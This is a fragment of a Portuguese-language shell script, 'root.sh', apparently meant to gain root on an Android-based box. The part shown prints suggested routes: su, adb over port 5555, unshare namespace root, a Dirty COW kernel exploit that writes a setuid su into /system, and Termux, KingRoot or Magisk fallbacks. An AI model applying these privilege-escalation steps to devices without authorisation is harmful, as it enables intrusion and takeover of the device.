        emit '      su -c "<comando>" na caixa; adb connect %s:5555 se adbd subiu\n' "${IP3:-IP_DA_CAIXA}" ;;
      *"namespace"*)
        emit '      unshare -Ur sh -c "<comando>" (root de namespace); /system/xbin/su 4755 criado se o cp/chmod passou\n' ;;
      *"dirty"*)
        emit '      kernel aceita Dirty COW: gravar su/script em /system via root/dirtyc0w; chmod 4755 dentro de unshare -U -m\n' ;;
      *)
        emit '      root obtido: usar su/unshare conforme os ok acima\n' ;;
    esac
  else
    if [ "$ADBD_OK" = 1 ]; then
      emit '      adb connect %s:5555 da LAN → adb shell (terminal sem root)\n' "${IP3:-IP_DA_CAIXA}"
    elif [ "$TERMUX_OK" = 1 ]; then
      emit '      Termux: pkg install tsu → su do Termux (KingRoot responde ao app?)\n'
    elif [ "$NS_OK" = 1 ]; then
      emit '      unshare -Ur sh -c "<comando>" (root de namespace, mesmo sem su)\n'
    else
      emit '      nada deu root: Magisk via recovery (reboot recovery) ou pendrive Ubuntu (coleta.sh roda em Linux com sudo)\n'
    fi
  fi
}

# ---------- corpo ----------
emit 'root.sh — virar root na caixa\n'
emit '    script: %s\n' "$SELF"
emit '    repo: %s\n' "$REPO"
p0
p1
p2
p3
p4
p5
p6
p7
p9
p8
exit 0
